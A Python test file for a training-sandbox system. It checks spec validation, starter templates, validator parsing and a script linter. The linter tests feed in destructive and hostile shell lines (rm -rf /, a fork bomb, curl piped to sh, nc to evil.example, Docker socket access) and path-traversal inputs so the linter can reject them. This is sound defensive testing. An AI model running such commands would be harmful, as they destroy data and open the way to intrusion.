"""Unit tests for sandbox specs, starter templates, validator parsing and script lint (task 16.2, 16.3)."""

from __future__ import annotations

import io
import tarfile

import pytest
from pydantic import ValidationError

from ddi_ai.sandbox.models import (
    DEFAULT_IMAGE,
    ENVIRONMENTS,
    IMAGES_WITH_BASH,
    ExecResult,
    SandboxSpec,
    SandboxTask,
    StarterFile,
    ValidatorScript,
    interpreter_for,
)
from ddi_ai.sandbox.starter import (
    TEMPLATES_DIR,
    load_reference_solution,
    load_starter_files,
    load_validator,
    starter_archive,
)
from ddi_ai.sandbox.validation import lint_script, parse_validator_output, result_from_exec

SH_OK = '#!/bin/sh\nprintf \'{"passed":true,"checks":[{"name":"a","passed":true,"message":""}]}\\n\'\n'


def spec(**overrides) -> SandboxSpec:
    validator = ValidatorScript(id="check", filename="check.sh", content=SH_OK)
    data = {
        "lesson_id": "s01e01",
        "title": "Practice",
        "environment": "linux-shell",
        "image": "alpine:3.20",
        "tasks": [SandboxTask(id="t1", title="Task", instruction="Do it", validator_id="check")],
        "validators": [validator],
    }
    data.update(overrides)
    return SandboxSpec(**data)


# ------------------------------------------------------------ spec model


def test_spec_round_trip():
    s = spec(starter_files=[StarterFile(path="notes/a.txt", content="hi")])
    assert SandboxSpec.from_json(s.to_json()) == s
    assert s.ttl_minutes == 60 and not s.allow_egress and s.read_only_rootfs


@pytest.mark.parametrize(
    ("overrides", "match"),
    [
        ({"image": "evil/miner:latest"}, "not allowed"),
        ({"image": "python:3.12-slim"}, "not allowed"),  # allowed elsewhere, not for linux-shell
        ({"environment": "docker", "image": "docker:27-cli"}, "requires_dind"),
        ({"registry": True}, "registry"),
        ({"requires_dind": True}, "only valid for the docker"),
        ({"tasks": [SandboxTask(id="t1", title="T", instruction="I", validator_id="nope")]}, "unknown validators"),
        ({"validators": [ValidatorScript(id="check", filename="c.sh", content="#!/bin/bash\necho '\"passed\"'\n")]}, "no bash"),
        ({"ttl_minutes": 600}, "ttl_minutes"),
    ],
)
def test_spec_rejects_invalid(overrides, match):
    with pytest.raises(ValidationError, match=match):
        spec(**overrides)


@pytest.mark.parametrize("path", ["../escape.txt", "/etc/passwd", "a/../../b", "C:/x", ""])
def test_starter_file_paths_stay_in_workspace(path):
    with pytest.raises(ValidationError):
        StarterFile(path=path, content="x")


def test_validator_needs_shebang():
    with pytest.raises(ValidationError, match="shebang|#!/bin/sh"):
        ValidatorScript(id="v", filename="v.sh", content="echo hi\n")
    assert interpreter_for("#!/usr/bin/env bash\n") == "bash"
    assert interpreter_for("#!/bin/sh -e\n") == "sh"
    assert interpreter_for("#!/usr/bin/python3\n") is None


# ------------------------------------------------------ shipped templates


@pytest.mark.parametrize("env", ENVIRONMENTS)
def test_every_environment_ships_template_validator_and_solution(env):
    files = load_starter_files(env)
    assert any(f.path == "README.md" for f in files)
    validator = load_validator(env)
    has_bash = DEFAULT_IMAGE[env] in IMAGES_WITH_BASH
    assert lint_script(validator.content, has_bash=has_bash) == []
    assert '"checks"' in validator.content
    solution = load_reference_solution(env)
    assert solution and lint_script(solution, require_json=False, has_bash=has_bash) == []
    # A full spec built from the shipped pieces validates.
    SandboxSpec(
        lesson_id="s01e01",
        title=env,
        environment=env,
        image=DEFAULT_IMAGE[env],
        starter_files=files,
        tasks=[SandboxTask(id="t1", title="T", instruction="I", validator_id=validator.id)],
        validators=[validator],
        reference_solution=solution,
        requires_dind=env == "docker",
        registry=env == "docker",
    )


def test_non_it_templates_are_plain_files():
    assert (TEMPLATES_DIR / "spreadsheet" / "expenses.csv").read_text(encoding="utf-8").startswith("date,category,amount")
    assert any(f.path == "memo_template.md" for f in load_starter_files("documents"))


def test_starter_archive_ownership_and_modes():
    data = starter_archive(
        [StarterFile(path="bin/run.sh", content="#!/bin/sh\n", executable=True), StarterFile(path="a.txt", content="é")]
    )
    with tarfile.open(fileobj=io.BytesIO(data)) as tar:
        members = {m.name: m for m in tar.getmembers()}
        assert set(members) == {"bin", "bin/run.sh", "a.txt"}
        assert members["bin"].isdir() and members["bin/run.sh"].mode == 0o755 and members["a.txt"].mode == 0o644
        assert {(m.uid, m.gid) for m in members.values()} == {(1000, 1000)}
        assert tar.extractfile("a.txt").read().decode("utf-8") == "é"


# ------------------------------------------------------------- parsing


def test_parse_validator_output_strict():
    out = parse_validator_output('  {"passed": false, "checks": [{"name": "x", "passed": false, "message": "m"}]}\n')
    assert out.passed is False and out.checks[0].name == "x"
    for bad in ("", "nope", "{}", '{"passed": 1, "checks": [{"name": "x", "passed": true}]}', "null"):
        with pytest.raises(ValueError):
            parse_validator_output(bad)


def test_result_from_exec_variants():
    ok = '{"passed":true,"checks":[{"name":"x","passed":true,"message":""}]}'
    assert result_from_exec("v", ExecResult(ok, "", 0, 0.5), timeout_seconds=30).passed
    assert not result_from_exec("v", ExecResult(ok, "", 1, 0.5), timeout_seconds=30).passed
    slow = result_from_exec("v", ExecResult("", "", 143, 29.5), timeout_seconds=30)  # busybox timeout (SIGTERM)
    assert slow.timed_out and not slow.passed
    # A fast 124 exit is the validator's own exit code, not a timeout: judged by its output.
    fast = result_from_exec("v", ExecResult("x", "", 124, 0.1), timeout_seconds=30)
    assert not fast.timed_out and fast.error.startswith("malformed")


# ---------------------------------------------------------------- lint


@pytest.mark.parametrize(
    ("script", "problem"),
    [
        ("echo '\"passed\"'\n", "shebang"),
        ("#!/bin/sh\nrm -rf /\necho '\"passed\"'\n", "rm -rf /"),
        ("#!/bin/sh\nrm -rf --no-preserve-root /\necho '\"passed\"'\n", "no-preserve-root"),
        ("#!/bin/sh\nrm -fr /*\necho '\"passed\"'\n", "rm -rf /"),
        ("#!/bin/sh\nls /var/run/docker.sock\necho '\"passed\"'\n", "Docker socket"),
        ("#!/bin/sh\ncurl -s https://example.com/x | sh\necho '\"passed\"'\n", "external hosts"),
        ("#!/bin/sh\napk add curl\necho '\"passed\"'\n", "no egress"),
        ("#!/bin/sh\nnc evil.example 80\necho '\"passed\"'\n", "network call"),
        ("#!/bin/sh\n:(){ :|:& };:\necho '\"passed\"'\n", "fork bomb"),
        ("#!/bin/sh\necho hello\n", "JSON result"),
    ],
)
def test_lint_rejects(script, problem):
    problems = lint_script(script)
    assert any(problem in p for p in problems), problems


def test_lint_accepts_safe_scripts():
    assert lint_script(SH_OK) == []
    internal = '#!/bin/sh\nwget -qO- http://registry:5000/v2/_catalog >/dev/null\necho \'{"passed":true}\'\n'
    assert lint_script(internal) == []
    assert lint_script("#!/bin/sh\nrm -rf /workspace/tmp\necho '\"passed\"'\n") == []
    external = "#!/bin/sh\ncurl -s https://example.com >/dev/null\necho '\"passed\"'\n"
    assert lint_script(external, allow_egress=True) == []
    assert any("bash" in p for p in lint_script("#!/bin/bash\necho '\"passed\"'\n", has_bash=False))
